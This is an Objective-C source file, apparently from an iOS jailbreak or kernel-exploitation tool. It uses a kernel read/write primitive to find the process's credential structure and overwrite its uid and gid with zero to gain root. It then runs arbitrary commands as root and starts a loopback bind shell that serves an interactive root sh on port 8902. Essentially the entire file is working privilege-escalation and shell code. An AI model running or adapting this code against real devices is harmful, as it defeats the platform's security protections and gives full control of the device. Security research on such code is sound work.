#import "rootshell.h"
#import "krw_safe.h"
#import "krw.h"

#import <arpa/inet.h>
#import <errno.h>
#import <fcntl.h>
#import <netinet/in.h>
#import <poll.h>
#import <signal.h>
#import <spawn.h>
#import <stdlib.h>
#import <string.h>
#import <sys/socket.h>
#import <sys/stat.h>
#import <sys/wait.h>
#import <time.h>
#import <unistd.h>

// lara-f2's 24A435 panic-42 RO window ([0xffffffe090000000, 0xffffffe0de000000)).
// The layout is SPTM-versioned, not per-build; if ucred lands inside it a
// store faults and panics, so elevation refuses unless RS_FORCE_RO=1.
static const uint64_t kRsReadOnlyWindowStart = 0xffffffe090000000ULL;
static const uint64_t kRsReadOnlyWindowEnd = 0xffffffe0de000000ULL;

static BOOL gRsLocated;
static uint64_t gRsProc;
static uint64_t gRsProcRO;
static uint64_t gRsUcred;
static NSString *gRsLocateError;

static uint64_t gRsPatchAddress[32];
static uint32_t gRsPatchOriginal[32];
static NSUInteger gRsPatchCount;

static int gRsShellFD = -1;
static dispatch_source_t gRsShellSource;
static dispatch_queue_t gRsShellQueue;

#pragma mark - helpers

static BOOL RsInReadOnlyWindow(uint64_t address) {
    return address >= kRsReadOnlyWindowStart &&
           address < kRsReadOnlyWindowEnd;
}

static BOOL RsForceAllowed(void) {
    const char *v = getenv("RS_FORCE_RO");
    return v && v[0] && strcmp(v, "0") != 0;
}

static void RsFindRun(const uint8_t *buf, size_t size, uint32_t value,
                      NSUInteger *runStart, NSUInteger *runLen) {
    *runStart = 0;
    *runLen = 0;
    size_t bestStart = 0, bestLen = 0, curStart = 0, curLen = 0;
    // Skip the ucred header (refcount/hash); the uid cluster starts later.
    for (size_t off = 0x10; off + 4 <= size; off += 4) {
        uint32_t v = 0;
        memcpy(&v, buf + off, 4);
        if (v == value) {
            if (curLen == 0) curStart = off;
            curLen++;
            if (curLen > bestLen) {
                bestLen = curLen;
                bestStart = curStart;
            }
        } else {
            curLen = 0;
        }
    }
    *runStart = bestStart;
    *runLen = bestLen;
}

#pragma mark - locate

static BOOL RsLocate(NSString **error) {
    if (gRsLocated) return YES;
    if (!krw_is_ready()) {
        gRsLocateError = @"KRW is not ready";
        if (error) *error = gRsLocateError;
        return NO;
    }
    KRWProcessLayout layout;
    memset(&layout, 0, sizeof layout);
    if (!krw_process_layout(&layout) || !layout.allproc ||
        !layout.procPidOffset || !layout.procROOffset ||
        !layout.procROCredOffset) {
        gRsLocateError = @"process layout is unavailable (KPF did not resolve allproc/proc_ro/ucred)";
        if (error) *error = gRsLocateError;
        return NO;
    }
    KRWInfo info = krw_info();
    uint64_t head = 0;
    if (__builtin_add_overflow(layout.allproc, info.kernelSlide, &head) ||
        !krws_is_kernel_pointer(head)) {
        gRsLocateError = @"allproc + slide is not a kernel address";
        if (error) *error = gRsLocateError;
        return NO;
    }
    uint64_t proc = 0;
    if (krws_kread64(head, &proc) != KRWStatusOK ||
        !krws_is_kernel_pointer(proc)) {
        gRsLocateError = [NSString stringWithFormat:@"allproc head read failed: %@",
                          krws_last_error()];
        if (error) *error = gRsLocateError;
        return NO;
    }
    const int self = getpid();
    uint64_t found = 0;
    for (int i = 0; proc && i < 4096; i++) {
        uint32_t pid = 0;
        if (krws_kread32(proc + layout.procPidOffset, &pid) != KRWStatusOK) break;
        if ((int)pid == self) {
            found = proc;
            break;
        }
        uint64_t next = 0;
        if (krws_kread64(proc, &next) != KRWStatusOK) break;
        if (next == proc || next == head) break;
        proc = next;
    }
    if (!found) {
        gRsLocateError = [NSString stringWithFormat:@"pid %d not found on allproc", self];
        if (error) *error = gRsLocateError;
        return NO;
    }
    uint64_t procRO = 0;
    if (krws_kread64(found + layout.procROOffset, &procRO) != KRWStatusOK) {
        gRsLocateError = @"proc_ro read failed";
        if (error) *error = gRsLocateError;
        return NO;
    }
    procRO = krws_strip_pac(procRO);
    if (!krws_is_kernel_pointer(procRO)) {
        gRsLocateError = @"proc_ro is not a kernel pointer";
        if (error) *error = gRsLocateError;
        return NO;
    }
    // proc_ro->p_proc_ro (offset 0) must point back at our proc.
    uint64_t backref = 0;
    if (krws_kread64(procRO, &backref) != KRWStatusOK ||
        krws_strip_pac(backref) != krws_strip_pac(found)) {
        gRsLocateError = @"proc_ro back-reference mismatch";
        if (error) *error = gRsLocateError;
        return NO;
    }
    uint64_t ucred = 0;
    if (krws_kread64(procRO + layout.procROCredOffset, &ucred) != KRWStatusOK) {
        gRsLocateError = @"p_ucred read failed";
        if (error) *error = gRsLocateError;
        return NO;
    }
    ucred = krws_strip_pac(ucred);
    if (!krws_is_kernel_pointer(ucred)) {
        gRsLocateError = @"ucred is not a kernel pointer";
        if (error) *error = gRsLocateError;
        return NO;
    }
    gRsProc = found;
    gRsProcRO = procRO;
    gRsUcred = ucred;
    gRsLocated = YES;
    return YES;
}

#pragma mark - elevate / drop / status

static void RsRollback(void) {
    for (NSUInteger i = gRsPatchCount; i > 0; i--) {
        (void)krws_kwrite32(gRsPatchAddress[i - 1], gRsPatchOriginal[i - 1]);
    }
    gRsPatchCount = 0;
}

NSString *rs_root_elevate(NSString **detail) {
    NSMutableString *d = [NSMutableString string];
    if (getuid() == 0 && geteuid() == 0) {
        if (detail) *detail = @"already uid=0";
        return @"ROOT already active";
    }
    NSString *locError = nil;
    if (!RsLocate(&locError)) {
        if (detail) *detail = locError ?: @"locate failed";
        return @"ROOT failed";
    }
    [d appendFormat:@"proc=0x%llx proc_ro=0x%llx ucred=0x%llx\n",
        gRsProc, gRsProcRO, gRsUcred];
    if (RsInReadOnlyWindow(gRsUcred) || RsInReadOnlyWindow(gRsUcred + 0xff)) {
        [d appendFormat:@"ucred in SPTM RO window [0x%llx,0x%llx)",
            kRsReadOnlyWindowStart, kRsReadOnlyWindowEnd];
        if (!RsForceAllowed()) {
            if (detail) *detail = [d copy];
            return @"ROOT refused (RO window; set RS_FORCE_RO=1 to override)";
        }
        [d appendString:@" (RS_FORCE_RO override)"];
    }

    uint8_t buf[0x100];
    if (krws_kreadbuf(gRsUcred, buf, sizeof buf) != KRWStatusOK) {
        if (detail) *detail = [NSString stringWithFormat:@"ucred read failed: %@",
                               krws_last_error()];
        return @"ROOT failed";
    }
    const uint32_t uid = (uint32_t)getuid();
    const uint32_t gid = (uint32_t)getgid();
    NSUInteger uidStart = 0, uidLen = 0, gidStart = 0, gidLen = 0;
    RsFindRun(buf, sizeof buf, uid, &uidStart, &uidLen);
    RsFindRun(buf, sizeof buf, gid, &gidStart, &gidLen);
    [d appendFormat:@"uid=%u run@0x%lx x%lu gid=%u run@0x%lx x%lu\n",
        uid, (unsigned long)uidStart, (unsigned long)uidLen,
        gid, (unsigned long)gidStart, (unsigned long)gidLen];
    if (uidLen < 3) {
        if (detail) *detail = [d copy];
        return @"ROOT failed (uid cluster not found in ucred)";
    }

    // Build the patch list: the uid run, plus the gid run when it is a
    // different range (mobile has uid==gid==501, so the runs coincide).
    gRsPatchCount = 0;
    for (NSUInteger i = 0; i < uidLen && gRsPatchCount < 32; i++) {
        gRsPatchAddress[gRsPatchCount++] = gRsUcred + uidStart + i * 4;
    }
    if (gidLen >= 3) {
        for (NSUInteger i = 0; i < gidLen && gRsPatchCount < 32; i++) {
            uint64_t a = gRsUcred + gidStart + i * 4;
            BOOL dup = NO;
            for (NSUInteger j = 0; j < gRsPatchCount; j++) {
                if (gRsPatchAddress[j] == a) { dup = YES; break; }
            }
            if (!dup) gRsPatchAddress[gRsPatchCount++] = a;
        }
    }

    for (NSUInteger i = 0; i < gRsPatchCount; i++) {
        uint32_t orig = 0;
        if (krws_kread32(gRsPatchAddress[i], &orig) != KRWStatusOK) {
            RsRollback();
            if (detail) *detail = [d copy];
            return @"ROOT failed (cred readback)";
        }
        gRsPatchOriginal[i] = orig;
        if (krws_kwrite32(gRsPatchAddress[i], 0) != KRWStatusOK) {
            gRsPatchCount = i + 1;
            RsRollback();
            if (detail) *detail = [d copy];
            return @"ROOT failed (cred write)";
        }
    }

    if (getuid() == 0 && geteuid() == 0 && getgid() == 0 && getegid() == 0) {
        [d appendFormat:@"patched=%lu uid now %d/%d gid now %d/%d",
            (unsigned long)gRsPatchCount, getuid(), geteuid(), getgid(), getegid()];
        if (detail) *detail = [d copy];
        return @"ROOT ok (memory only)";
    }
    // The kernel did not reflect the change: put everything back.
    RsRollback();
    [d appendFormat:@"verify failed uid=%d/%d gid=%d/%d (restored)",
        getuid(), geteuid(), getgid(), getegid()];
    if (detail) *detail = [d copy];
    return @"ROOT failed";
}

NSString *rs_root_drop(void) {
    if (gRsPatchCount == 0) {
        return getuid() == 0 ? @"ROOT drop: no saved originals" : @"ROOT drop: not elevated";
    }
    RsRollback();
    return [NSString stringWithFormat:@"ROOT drop: uid=%d euid=%d gid=%d",
            getuid(), geteuid(), getgid()];
}

NSString *rs_status(void) {
    NSString *loc = nil;
    if (!RsLocate(&loc) && loc) {
        return [NSString stringWithFormat:@"uid=%d euid=%d gid=%d (%@)",
                getuid(), geteuid(), getgid(), loc];
    }
    return [NSString stringWithFormat:
        @"uid=%d euid=%d gid=%d proc=0x%llx proc_ro=0x%llx ucred=0x%llx patches=%lu%s",
        getuid(), geteuid(), getgid(), gRsProc, gRsProcRO, gRsUcred,
        (unsigned long)gRsPatchCount,
        RsInReadOnlyWindow(gRsUcred) ? " RO_WINDOW" : ""];
}

#pragma mark - command execution

static NSArray<NSString *> *RsTokenize(NSString *command) {
    NSMutableArray<NSString *> *tokens = [NSMutableArray array];
    NSMutableString *cur = [NSMutableString string];
    BOOL inSingle = NO, inDouble = NO, has = NO;
    for (NSUInteger i = 0; i < command.length; i++) {
        unichar c = [command characterAtIndex:i];
        if (inSingle) {
            if (c == '\'') inSingle = NO; else { [cur appendFormat:@"%C", c]; has = YES; }
            continue;
        }
        if (inDouble) {
            if (c == '"') inDouble = NO; else { [cur appendFormat:@"%C", c]; has = YES; }
            continue;
        }
        if (c == '\'') { inSingle = YES; has = YES; continue; }
        if (c == '"') { inDouble = YES; has = YES; continue; }
        if (c == '\\' && i + 1 < command.length) {
            i++;
            [cur appendFormat:@"%C", [command characterAtIndex:i]];
            has = YES;
            continue;
        }
        if (c == ' ' || c == '\t' || c == '\n') {
            if (cur.length || has) {
                [tokens addObject:[cur copy]];
                cur = [NSMutableString string];
                has = NO;
            }
            continue;
        }
        [cur appendFormat:@"%C", c];
        has = YES;
    }
    if (cur.length || has) [tokens addObject:[cur copy]];
    return tokens;
}

static char **RsCStringArray(NSArray<NSString *> *strings) {
    char **argv = calloc(strings.count + 1, sizeof(char *));
    if (!argv) return NULL;
    for (NSUInteger i = 0; i < strings.count; i++) {
        argv[i] = strdup(strings[i].UTF8String ?: "");
        if (!argv[i]) {
            for (NSUInteger j = 0; j < i; j++) free(argv[j]);
            free(argv);
            return NULL;
        }
    }
    argv[strings.count] = NULL;
    return argv;
}

static void RsFreeCStringArray(char **argv) {
    if (!argv) return;
    for (size_t i = 0; argv[i]; i++) free(argv[i]);
    free(argv);
}

static NSString *RsDataToString(NSData *data) {
    NSString *s = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
    if (s) return s;
    // Lossy fallback for non-UTF-8 output (binary-safe enough for a shell).
    return [[NSString alloc] initWithBytes:data.bytes length:data.length
                                  encoding:NSISOLatin1StringEncoding] ?: @"";
}

NSString *rs_run_command(NSString *command, int *exitStatus, NSTimeInterval timeout) {
    if (exitStatus) *exitStatus = -1;
    if (command.length == 0) return @"";

    const BOOL useShell = access("/bin/sh", X_OK) == 0;
    char **argv = NULL;
    const char *exe = NULL;
    if (useShell) {
        exe = "/bin/sh";
        argv = RsCStringArray(@[ @"/bin/sh", @"-c", command ]);
    } else {
        NSArray<NSString *> *tokens = RsTokenize(command);
        if (tokens.count == 0) return @"";
        if (access(tokens[0].UTF8String, X_OK) != 0) {
            return [NSString stringWithFormat:@"%@: no /bin/sh and not executable", tokens[0]];
        }
        exe = tokens[0].UTF8String;
        argv = RsCStringArray(tokens);
    }
    if (!argv || !exe) {
        RsFreeCStringArray(argv);
        return @"command: out of memory";
    }

    int pfd[2];
    if (pipe(pfd) != 0) {
        RsFreeCStringArray(argv);
        return [NSString stringWithFormat:@"pipe: %s", strerror(errno)];
    }
    posix_spawn_file_actions_t actions;
    posix_spawn_file_actions_init(&actions);
    posix_spawn_file_actions_adddup2(&actions, pfd[1], STDOUT_FILENO);
    posix_spawn_file_actions_adddup2(&actions, pfd[1], STDERR_FILENO);
    posix_spawn_file_actions_addclose(&actions, pfd[0]);
    if (pfd[1] != STDOUT_FILENO && pfd[1] != STDERR_FILENO) {
        posix_spawn_file_actions_addclose(&actions, pfd[1]);
    }
    char *envp[] = {
        "PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
        "HOME=/var/mobile",
        "USER=root",
        NULL,
    };
    pid_t pid = 0;
    int spawnRC = posix_spawn(&pid, exe, &actions, NULL, argv, envp);
    posix_spawn_file_actions_destroy(&actions);
    RsFreeCStringArray(argv);
    close(pfd[1]);
    if (spawnRC != 0) {
        close(pfd[0]);
        return [NSString stringWithFormat:@"posix_spawn %s: %s", exe, strerror(spawnRC)];
    }

    NSMutableData *output = [NSMutableData data];
    const NSTimeInterval deadline = [NSDate date].timeIntervalSinceReferenceDate + timeout;
    const size_t outputLimit = 512 * 1024;
    BOOL eof = NO;
    while (!eof) {
        struct pollfd p = { .fd = pfd[0], .events = POLLIN, .revents = 0 };
        int pr = poll(&p, 1, 100);
        if (pr > 0 && (p.revents & (POLLIN | POLLHUP | POLLERR))) {
            uint8_t chunk[4096];
            ssize_t n = read(pfd[0], chunk, sizeof chunk);
            if (n > 0) {
                [output appendBytes:chunk length:(NSUInteger)n];
                if (output.length >= outputLimit) break;
                continue;
            }
            if (n == 0) eof = YES;
            else if (errno != EINTR && errno != EAGAIN) eof = YES;
        }
        if ([NSDate date].timeIntervalSinceReferenceDate > deadline) break;
    }
    close(pfd[0]);

    int status = 0;
    BOOL reaped = NO;
    if (eof) {
        // The pipe closed; give the child a short window to exit.
        NSTimeInterval reapDeadline = [NSDate date].timeIntervalSinceReferenceDate + 2.0;
        while ([NSDate date].timeIntervalSinceReferenceDate < reapDeadline) {
            pid_t w = waitpid(pid, &status, WNOHANG);
            if (w == pid) { reaped = YES; break; }
            if (w < 0) break;
            usleep(10 * 1000);
        }
    }
    if (!reaped) {
        // Timed out or still running: terminate it.
        kill(pid, SIGKILL);
        waitpid(pid, &status, 0);
    }
    if (exitStatus) {
        *exitStatus = WIFEXITED(status) ? WEXITSTATUS(status)
                    : WIFSIGNALED(status) ? 128 + WTERMSIG(status) : -1;
    }
    return RsDataToString(output);
}

#pragma mark - interactive shell

static void RsServeShellClient(int fd) {
    if (access("/bin/sh", X_OK) != 0) {
        const char *msg = "no /bin/sh on this system; use /shell?cmd=\n";
        (void)write(fd, msg, strlen(msg));
        close(fd);
        return;
    }
    int one = 1;
    setsockopt(fd, SOL_SOCKET, SO_NOSIGPIPE, &one, sizeof one);
    posix_spawn_file_actions_t actions;
    posix_spawn_file_actions_init(&actions);
    posix_spawn_file_actions_adddup2(&actions, fd, STDIN_FILENO);
    posix_spawn_file_actions_adddup2(&actions, fd, STDOUT_FILENO);
    posix_spawn_file_actions_adddup2(&actions, fd, STDERR_FILENO);
    if (fd > STDERR_FILENO) posix_spawn_file_actions_addclose(&actions, fd);
    char *argv[] = { (char *)"sh", (char *)"-i", NULL };
    char *envp[] = {
        "PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
        "HOME=/var/mobile",
        "USER=root",
        "PS1=perfscope# ",
        NULL,
    };
    pid_t pid = 0;
    int rc = posix_spawn(&pid, "/bin/sh", &actions, NULL, argv, envp);
    posix_spawn_file_actions_destroy(&actions);
    if (rc != 0) {
        const char *msg = "posix_spawn failed\n";
        (void)write(fd, msg, strlen(msg));
        close(fd);
        return;
    }
    int status = 0;
    while (waitpid(pid, &status, 0) < 0 && errno == EINTR) { }
    close(fd);
}

BOOL rs_shell_listen(uint16_t port, NSString **error) {
    if (gRsShellFD >= 0) {
        if (error) *error = @"shell listener already open";
        return NO;
    }
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) {
        if (error) *error = [NSString stringWithFormat:@"socket: %s", strerror(errno)];
        return NO;
    }
    int one = 1;
    setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof one);
    struct sockaddr_in addr;
    memset(&addr, 0, sizeof addr);
    addr.sin_family = AF_INET;
    addr.sin_port = htons(port ?: 8902);
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (bind(fd, (struct sockaddr *)&addr, sizeof addr) != 0 ||
        listen(fd, 8) != 0) {
        if (error) *error = [NSString stringWithFormat:@"bind/listen %u: %s",
                             port ?: 8902, strerror(errno)];
        close(fd);
        return NO;
    }
    gRsShellFD = fd;
    gRsShellQueue = dispatch_queue_create("perfscope.rootshell",
                                          DISPATCH_QUEUE_CONCURRENT);
    dispatch_source_t src = dispatch_source_create(
        DISPATCH_SOURCE_TYPE_READ, (uintptr_t)fd, 0,
        dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0));
    dispatch_source_set_event_handler(src, ^{
        int client = accept(gRsShellFD, NULL, NULL);
        if (client < 0) return;
        dispatch_async(gRsShellQueue, ^{
            RsServeShellClient(client);
        });
    });
    gRsShellSource = src;
    dispatch_resume(src);
    return YES;
}

void rs_shell_close(void) {
    if (gRsShellSource) {
        dispatch_source_cancel(gRsShellSource);
        gRsShellSource = nil;
    }
    if (gRsShellFD >= 0) {
        close(gRsShellFD);
        gRsShellFD = -1;
    }
    gRsShellQueue = nil;
}
